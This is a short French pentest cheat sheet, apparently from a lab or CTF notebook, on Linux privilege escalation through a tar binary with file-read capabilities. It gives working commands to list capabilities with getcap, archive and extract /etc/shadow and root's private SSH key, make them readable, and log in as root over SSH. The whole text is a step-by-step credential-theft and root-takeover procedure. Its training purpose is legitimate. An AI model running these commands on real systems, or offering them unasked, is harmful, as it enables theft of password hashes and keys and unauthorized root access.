---
icon: spinner
---

# Capacités (tarS) - Élévation de privilèges Linux

## Élévation de privilèges (Capabilities)

```bash
getcap -r / 2>/dev/null
```

Utilisez la commande `getcap` pour explorer les capacités du système. Identifiez une capacité qui permet de lister tous les documents du système.

<figure><img src="../../.gitbook/assets/image (1749).png" alt=""><figcaption></figcaption></figure>

**Capture du fichier /etc/shadow avec tar**

Créez un dossier dans le répertoire /tmp et incluez le fichier /etc/shadow avec la commande suivante :

```bash
tarS -cvf shadow.tar /etc/shadow
```

Décompressez l'archive dans le répertoire /tmp. En tant que créateur, modifiez les droits pour pouvoir visualiser le contenu du fichier /etc/shadow.

```bash
tar -xvf /tmp/shadow.tar -C /tmp/
chmod 644 /tmp/etc/shadow
```

<figure><img src="../../.gitbook/assets/image (1750).png" alt=""><figcaption></figcaption></figure>

**Capture de la clé privée .ssh avec tar**

Capturez la clé privée .ssh de l'utilisateur root avec la commande suivante :

```bash
tarS -cvf id_rsa.tar /root/.ssh/id_rsa
```

<figure><img src="../../.gitbook/assets/image (1751).png" alt=""><figcaption></figcaption></figure>

**Connexion SSH avec la clé privée capturée:**

Utilisez la clé privée capturée pour établir une connexion SSH à l'utilisateur root sur la machine locale.

```bash
ssh -i id_rsa root@localhost -p 2082
```
